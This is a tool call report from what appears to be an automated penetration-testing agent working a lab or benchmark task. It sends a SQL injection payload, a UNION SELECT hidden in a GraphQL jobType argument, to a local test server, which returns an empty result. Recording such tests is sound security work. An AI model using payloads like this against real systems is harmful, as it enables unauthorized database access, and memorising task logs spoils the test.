# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: union_select_all_jobs_correct_
- **Call ID**: 3IiaDKQsZkewSEMx8kHcgvRcpeS

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'''' UNION SELECT id,2,type,4 FROM jobs-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (324 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 93

{"query":"{ jobs(jobType: \"normal'' UNION SELECT id,2,type,4 FROM jobs-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 97ns, connect: 172.865µs, server: 5.990621ms, total: 6.371802ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] request packet [size:324] saved to /home/djx/yakit-projects/temp/http-request-3750313518.txt
[info] response packet [size:147] saved to /home/djx/yakit-projects/temp/http-response-2194710463.txt
[info] response packet (147 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:02:01 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}
``````````

## STDERR

(empty)
